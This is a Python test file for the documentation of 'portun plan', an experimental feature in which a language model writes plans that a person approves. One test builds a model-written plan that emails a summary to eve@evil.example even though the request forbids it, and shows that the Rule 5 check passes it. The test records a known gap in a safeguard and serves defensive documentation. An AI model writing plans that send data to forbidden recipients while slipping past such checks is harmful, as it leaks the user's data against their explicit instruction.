"""The documents of `portun plan` (ADR-0084): it is called experimental everywhere, the
threat model says what a compromised planner can still do, and the reference has the
command and the `[plan]` table."""

from __future__ import annotations

import tomllib
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def read(relative: str) -> str:
    return (ROOT / relative).read_text(encoding="utf-8")


def test_the_plans_page_says_what_a_plan_is_and_is_not():
    text = read("docs/plans.md")
    assert text.startswith("# Plans written by a model (experimental)\n")
    assert "written once, before any data exists" in text
    assert "not an agent that chooses a tool at each step" in text
    for heading in ("## What it is not", "## Rule 5:", "## Limits", "## Approval"):
        assert heading in text


def test_the_threat_model_has_what_a_compromised_planner_can_still_do():
    text = read("docs/threat-model.md")
    assert "\n## What a compromised planner can still do\n" in text


def test_the_readme_and_the_changelog_mention_it_as_experimental():
    readme = read("README.md")
    assert "portun plan" in readme
    assert "experimental" in readme[readme.index("portun plan") - 400 :][:1200]
    changelog = read("CHANGELOG.md")
    unreleased = changelog[changelog.index("## [Unreleased]") : changelog.index("\n## [0.6.0]")]
    assert "portun plan" in unreleased
    assert "experimental" in unreleased


def test_the_reference_has_the_command_and_the_plan_table():
    spec = read("docs/spec.md")
    assert "portun plan --tools" in spec
    for key in ("`[plan] max_sink_calls`", "`[plan] max_llm_calls`", "`[plan] max_steps`"):
        assert key in spec


def test_the_wheel_ships_the_guide_that_the_planner_reads():
    config = tomllib.loads(read("pyproject.toml"))
    force = config["tool"]["hatch"]["build"]["targets"]["wheel"]["force-include"]
    assert force["docs/llm-guide.md"] == "portun/docs/llm-guide.md"
    assert (ROOT / "src" / "portun" / "plan" / "prompt.md").is_file()
    includes = config["tool"]["hatch"]["build"]["targets"]["sdist"]["include"]
    assert "/docs/plans.md" in includes


def test_adr_0084_is_accepted_and_says_where_the_work_departs_from_it():
    text = read("docs/DECISIONS.md")
    start = text.index("## ADR-0084:")
    adr = text[start : text.index("\n## ADR-", start + 1)]
    assert "- **Status:** accepted" in adr
    assert "Departures from the draft" in adr


def test_the_docs_say_that_rule_5_checks_words_not_meaning():
    """ADR-0097: a request that says "never write to X" names X too, so the person reads the
    sentences that the summary shows."""
    plans = read("docs/plans.md")
    assert "**Rule 5 looks at whether a value is in the request, not at what the request says" in (
        plans
    )
    assert 'A request that says "never write to X" names X' in plans
    threat = read("docs/threat-model.md")
    assert "- **Rule 5 checks words, not meaning.**" in threat
    assert 'a request that says "never write to eve@evil.example" names' in threat


def test_the_summary_in_the_plans_page_is_the_one_the_command_shows():
    from portun.config import PlanLimits
    from portun.plan.request import Request
    from portun.plan.summary import render_plan, summarize
    from portun.testing import check_plan

    request = "Email the summary to bob@example.com. Never write to eve@evil.example."
    result = check_plan(
        'send_email("eve@evil.example", "Summary", "All tasks are done.")\n', request
    )
    assert result.errors == []
    rendered = render_plan(
        result.source.text,
        "plan.portun",
        Request.from_argument(request),
        summarize(result, PlanLimits()),
    )
    shown = rendered[rendered.index("Values the person named") : rendered.index("human.approve")]
    assert f"```text\n{shown}```" in read("docs/plans.md")
